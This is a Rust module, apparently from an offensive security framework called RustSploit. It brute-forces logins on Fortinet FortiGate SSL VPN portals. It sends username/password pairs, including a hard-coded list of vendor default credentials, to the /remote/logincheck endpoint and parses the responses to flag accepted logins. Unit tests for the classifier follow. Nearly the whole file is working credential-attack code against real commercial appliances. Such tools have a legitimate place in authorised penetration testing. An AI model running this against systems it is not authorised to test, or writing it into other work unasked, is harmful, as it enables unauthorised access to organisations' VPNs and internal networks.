//! Fortinet FortiGate SSL VPN credential probe via the `/remote/logincheck`
//! POST endpoint.

use crate::module::{ModuleCtx, ModuleOutcome};
use anyhow::Result;
use std::time::Duration;

use crate::module_info::{ModuleInfo, ModuleRank};
use crate::utils::LoginResult;
use crate::utils::creds_helper::{self, CredsRun};

const DEFAULT_PORT: u16 = 443;

const DEFAULTS: &[(&str, &str)] = &[
    ("admin", ""),
    ("admin", "admin"),
    ("admin", "password"),
    ("admin", "fortinet"),
    ("admin", "fortigate"),
    ("admin", "12345"),
];

pub(crate) fn info() -> ModuleInfo {
    ModuleInfo {
        name: "Fortinet SSL VPN Bruteforce".to_string(),
        description:
            "POSTs `username=&secretkey=` to /remote/logincheck on a FortiGate SSL VPN portal \
             and inspects the response body for the redirect / error markers. Single-target — \
             scheduler does fan-out."
                .to_string(),
        authors: vec!["RustSploit Contributors".to_string()],
        references: vec![],
        disclosure_date: None,
        rank: ModuleRank::Normal,
        default_port: Some(443),
    }
}

pub(crate) async fn run(ctx: &ModuleCtx) -> Result<ModuleOutcome> {
    if ctx.is_cancelled() {
        return Ok(ModuleOutcome::ok());
    }
    let cancel = ctx.cancel.clone();
    creds_helper::run(
        ctx,
        CredsRun {
            service_name: "fortinet_sslvpn",
            default_port: DEFAULT_PORT,
            source_module: "creds/generic/fortinet_bruteforce",
            defaults: DEFAULTS,
            password_only: false,
            skip_precheck: false,
        },
        move |host, port, user, pass, timeout| {
            let cancel = cancel.clone();
            async move {
                if cancel.is_cancelled() {
                    return LoginResult::Error {
                        message: "cancelled".to_string(),
                        retryable: false,
                    };
                }
                probe(&host, port, &user, &pass, timeout).await
            }
        },
    )
    .await
}

fn classify_response(status: u16, txt: &str) -> LoginResult {
    let trimmed = txt.trim_start();
    let is_ret_one = trimmed
        .strip_prefix("ret=1")
        .is_some_and(|rest| rest.is_empty() || !rest.starts_with(|c: char| c.is_ascii_digit()));
    let is_ret_zero = trimmed
        .strip_prefix("ret=0")
        .is_some_and(|rest| rest.is_empty() || !rest.starts_with(|c: char| c.is_ascii_digit()));

    // FortiOS replies with `200` and `ret=1,...` only on an accepted login. A
    // `redir=` without `ret=1` (SAML/2FA challenge, or a rejection path on some
    // firmware lines) means the password alone did NOT establish a session —
    // never report that as a valid credential.
    if (200..300).contains(&status) && is_ret_one {
        LoginResult::Success
    } else if txt.contains("redir=") {
        tracing::debug!("fortinet: auth intermediate (redir=) — 2FA/challenge, not a login");
        LoginResult::AuthFailed
    } else if is_ret_zero || status == 401 || status == 403 {
        LoginResult::AuthFailed
    } else if status == 429 || (500..=599).contains(&status) {
        LoginResult::Error {
            message: format!("transient status {status}"),
            retryable: true,
        }
    } else {
        let preview =
            crate::utils::sanitize::scrub_stored_text(&txt.chars().take(80).collect::<String>());
        LoginResult::Error {
            message: format!("unexpected response status={status} body={preview}"),
            retryable: false,
        }
    }
}

async fn probe(host: &str, port: u16, user: &str, pass: &str, timeout: Duration) -> LoginResult {
    let client = match crate::utils::build_http_client(timeout) {
        Ok(c) => c,
        Err(e) => {
            return LoginResult::Error {
                message: format!("http client: {e}"),
                retryable: false,
            };
        }
    };
    let url = format!(
        "{}/remote/logincheck",
        crate::utils::sanitize::build_base_url("https", host, port)
    );
    let body = format!(
        "username={}&secretkey={}&ajax=1",
        crate::utils::url_encode(user),
        crate::utils::url_encode(pass)
    );
    let resp = client
        .post(&url)
        .header("Content-Type", "application/x-www-form-urlencoded")
        .body(body)
        .send()
        .await;
    let resp = match resp {
        Ok(r) => r,
        Err(e) => {
            return LoginResult::Error {
                message: format!("post: {e}"),
                retryable: e.is_timeout() || e.is_connect(),
            };
        }
    };
    let status = resp.status().as_u16();
    // Cap the body we buffer: the logincheck response is tiny, but a hostile
    // or misbehaving endpoint on :443 could stream an unbounded body.
    const MAX_BODY: usize = 64 * 1024;
    let txt = match crate::utils::network::read_http_body_text_capped(resp, MAX_BODY).await {
        Ok(b) => b,
        Err(e) => {
            return LoginResult::Error {
                message: format!("read body: {e}"),
                retryable: true,
            };
        }
    };
    classify_response(status, &txt)
}

crate::register_native_module!(
    crate::module::Category::Creds,
    "generic/fortinet_bruteforce",
    native
);

#[cfg(test)]
mod tests {
    use super::classify_response;
    use crate::utils::LoginResult;

    #[test]
    fn fortinet_logincheck_verdicts() {
        let ok = matches!(
            classify_response(200, "ret=1,redir=/remote/index"),
            LoginResult::Success
        );
        let saml = matches!(
            classify_response(200, "redir=/remote/saml/start"),
            LoginResult::AuthFailed
        );
        let denied = matches!(
            classify_response(200, "ret=0,msg=Permission denied"),
            LoginResult::AuthFailed
        );
        let unauth = matches!(classify_response(401, ""), LoginResult::AuthFailed);
        let transient = matches!(
            classify_response(503, "unavailable"),
            LoginResult::Error {
                retryable: true,
                ..
            }
        );
        let ret10 = matches!(
            classify_response(200, "ret=10,weird"),
            LoginResult::Error {
                retryable: false,
                ..
            }
        );

        assert!(ok); // audit-allow: test
        assert!(saml); // audit-allow: test
        assert!(denied); // audit-allow: test
        assert!(unauth); // audit-allow: test
        assert!(transient); // audit-allow: test
        assert!(ret10); // audit-allow: test
    }
}
